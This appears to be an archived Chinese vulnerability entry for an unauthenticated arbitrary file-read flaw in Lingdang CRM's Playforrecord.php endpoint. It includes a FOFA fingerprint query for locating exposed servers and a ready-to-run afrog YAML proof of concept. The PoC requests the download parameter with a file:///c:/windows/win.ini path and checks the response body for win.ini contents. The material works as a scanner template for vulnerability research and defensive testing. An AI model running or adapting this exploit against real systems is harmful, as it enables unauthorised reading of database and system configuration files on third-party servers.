---
title: 'lingdang-crm-playforrecord-fileread: 灵当CRM Playforrecord.php 任意文件读取漏洞'
cve: ''
severity: 高危
type: ''
vendor: 灵当
product: 灵当CRM Playforrecord
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/lingdang-crm-playforrecord-fileread.yaml
biupoc_url: https://poc.biu.life/ti/5-xj5Vjuxv2ukQVoXKjjMa1GDjpd0HfaByVT0wlUjBwEZROGWj3vSBs_9e1Zis80Pkrv1jqqJLy_bUs2JCJuJBhzWKpzj9P8oS-hmAK3Aaz6Ee_G1M8AOJlFJArOR-bSStlcysyVW7nAoA
references:
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%81%B5%E5%BD%93CRM/%E7%81%B5%E5%BD%93CRM%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3Playforrecord%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2025-9137.html
- https://mrxn.net/jswz/51mis-modules-Accounts-Playforrecord-download-fileread.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%81%B5%E5%BD%93CRM/%E7%81%B5%E5%BD%93CRM%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3pdf.php%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-8314.html
---

# lingdang-crm-playforrecord-fileread: 灵当CRM Playforrecord.php 任意文件读取漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/5-xj5Vjuxv2ukQVoXKjjMa1GDjpd0HfaByVT0wlUjBwEZROGWj3vSBs_9e1Zis80Pkrv1jqqJLy_bUs2JCJuJBhzWKpzj9P8oS-hmAK3Aaz6Ee_G1M8AOJlFJArOR-bSStlcysyVW7nAoA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：灵当CRM Playforrecord
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

灵当CRM Playforrecord.php 接口存在任意文件读取漏洞，未经身份验证攻击者可通过该漏洞读取系统重要文件（如数据库配置文件、系统配置文件）、数据库配置文件等等，导致网站处于极度不安全状态fofa: body="crmcommon/js/jquery/jquery-1.10.1.min.js" || body="http://localhost:8088/crm/index.php" && body="ldcrm.base.js" || title="灵当CRM"

## PoC

```yaml
id: lingdang-crm-playforrecord-fileread

info:
  name: 灵当CRM Playforrecord.php 任意文件读取漏洞
  author: avic123
  severity: high
  verified: true
  description: |-
    灵当CRM Playforrecord.php 接口存在任意文件读取漏洞，未经身份验证攻击者可通过该漏洞读取系统重要文件（如数据库配置文件、系统配置文件）、数据库配置文件等等，导致网站处于极度不安全状态
    fofa: body="crmcommon/js/jquery/jquery-1.10.1.min.js" || body="http://localhost:8088/crm/index.php" && body="ldcrm.base.js" || title="灵当CRM"
  reference:
    - https://cn-sec.com/archives/4331348.html
  tags: lingdang,crm,fileread
  created: 2025/08/06

rules:
  r0:
    request:
      method: GET
      path: /crm/modules/Accounts/Playforrecord.php?download=file:///c:/windows/win.ini
    expression: |
      (response.status == 200 || response.status == 206) &&
      response.body.ibcontains(b"[fonts]") &&
      response.body.ibcontains(b"[extensions]")
expression: r0()
```

独立文件：[`pocs/2025/2025_lingdang-crm-playforrecord-fileread-灵当crm-playforrecord-php-任意文件读取漏洞.yaml`](../../pocs/2025/2025_lingdang-crm-playforrecord-fileread-灵当crm-playforrecord-php-任意文件读取漏洞.yaml)


## 参考链接

- 来源：https://github.com/zan8in/afrog/blob/main/pocs/afrog-pocs/vulnerability/lingdang-crm-playforrecord-fileread.yaml
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%81%B5%E5%BD%93CRM/%E7%81%B5%E5%BD%93CRM%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3Playforrecord%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2025-9137.html
- https://mrxn.net/jswz/51mis-modules-Accounts-Playforrecord-download-fileread.html
- https://github.com/eeeeeeeeee-code/POC/blob/main/wpoc/%E7%81%B5%E5%BD%93CRM/%E7%81%B5%E5%BD%93CRM%E7%B3%BB%E7%BB%9F%E6%8E%A5%E5%8F%A3pdf.php%E6%8E%A5%E5%8F%A3%E5%A4%84%E5%AD%98%E5%9C%A8%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9E.md
- https://ddpoc.com/DVB-2024-8314.html
